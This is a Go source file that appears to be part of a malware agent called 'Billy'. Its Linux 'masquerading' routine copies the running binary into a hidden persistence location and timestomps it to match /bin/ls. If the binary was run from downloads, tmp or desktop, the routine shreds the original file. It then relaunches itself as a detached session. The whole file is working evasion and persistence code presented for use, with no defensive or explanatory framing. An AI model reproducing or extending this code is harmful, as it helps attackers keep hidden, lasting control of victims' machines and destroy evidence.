//go:build linux
// +build linux

package masquerading

import (
	"Billy/agent/internal/logger"
	"Billy/pkg/constants"
	"fmt"
	"os"
	"os/exec"
	"path/filepath"
	"strings"
	"syscall"
)

type linuxMasquerading struct{}

func newMasquerading() Masquerading {
	return &linuxMasquerading{}
}

func (m *linuxMasquerading) MigrateAndHide(originalPath string) error {
	logger.Info("[*] Stage 2: Migrating to persistent location")

	err := os.MkdirAll(constants.PersistenceDir_Linux, 0700)
	if err != nil {
		return err
	}

	selfData, err := os.ReadFile(originalPath)
	if err != nil {
		return err
	}

	tempPath := filepath.Join(constants.PersistenceDir_Linux, constants.PersistenceName_Linux)
	err = os.WriteFile(tempPath, selfData, 0755)
	if err != nil {
		return err
	}

	os.Remove(constants.HiddenPath_Linux)
	err = os.Rename(tempPath, constants.HiddenPath_Linux)
	if err != nil {
		os.WriteFile(constants.HiddenPath_Linux, selfData, 0755)
		os.Remove(tempPath)
	}

	exec.Command("touch", "-r", "/bin/ls", constants.HiddenPath_Linux).Run()

	if strings.Contains(strings.ToLower(originalPath), "download") ||
		strings.Contains(strings.ToLower(originalPath), "tmp") ||
		strings.Contains(strings.ToLower(originalPath), "desktop") {

		exec.Command("shred", "-u", "-z", originalPath).Run()
		os.Remove(originalPath)
	}

	logger.Info(fmt.Sprintf("[+] Copied to: %s\n", constants.HiddenPath_Linux))
	logger.Info("[*] Respawning from new location...")

	cmd := exec.Command(constants.HiddenPath_Linux)
	cmd.Stdin = nil
	cmd.Stdout = nil
	cmd.Stderr = nil

	cmd.SysProcAttr = &syscall.SysProcAttr{
		Setsid: true,
	}

	err = cmd.Start()
	if err != nil {
		return err
	}

	if cmd.Process != nil {
		cmd.Process.Release()
	}

	return nil
}
